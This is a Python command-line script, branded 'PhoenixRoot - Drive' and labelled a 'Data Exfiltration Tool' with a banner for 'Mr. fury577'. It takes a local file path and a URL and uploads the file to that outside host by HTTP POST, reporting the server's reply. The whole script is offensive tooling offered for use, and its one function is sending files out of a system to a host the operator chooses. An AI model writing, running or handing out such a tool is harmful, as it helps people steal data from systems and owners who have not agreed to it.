import sys
import argparse
import requests
import os
from rich.console import Console
from rich.panel import Panel
from rich.text import Text
from rich.progress import track

console = Console()

def banner():
    banner_text = Text("Welcome Mr. fury577", style="bold cyan")
    console.print(Panel(banner_text, title="[bold red]PhoenixRoot - Drive[/bold red]", subtitle="Data Exfiltration Tool", border_style="red"))

def exfiltrate(file_path, url):
    if not os.path.exists(file_path):
        console.print(f"[bold red][!] Error: File {file_path} not found.[/bold red]")
        return

    file_size = os.path.getsize(file_path)
    console.print(f"[bold yellow][!] Exfiltrating {file_path} ({file_size} bytes) to {url}...[/bold yellow]")

    try:
        with open(file_path, 'rb') as f:
            files = {'file': f}
            response = requests.post(url, files=files, timeout=30)
            
        if response.status_code == 200:
            console.print(f"[bold green][+] Success! Server response: {response.text[:100]}[/bold green]")
        else:
            console.print(f"[bold red][!] Failed. Server returned status code {response.status_code}[/bold red]")
            console.print(f"[bold red]Response: {response.text[:200]}[/bold red]")
            
    except requests.exceptions.RequestException as e:
        console.print(f"[bold red][!] Error during exfiltration: {e}[/bold red]")

def main():
    banner()
    parser = argparse.ArgumentParser(description="Data Exfiltration Tool")
    parser.add_argument("-f", "--file", required=True, help="File to exfiltrate")
    parser.add_argument("-u", "--url", required=True, help="Target URL for POST upload")
    
    args = parser.parse_args()
    
    exfiltrate(args.file, args.url)

if __name__ == "__main__":
    main()
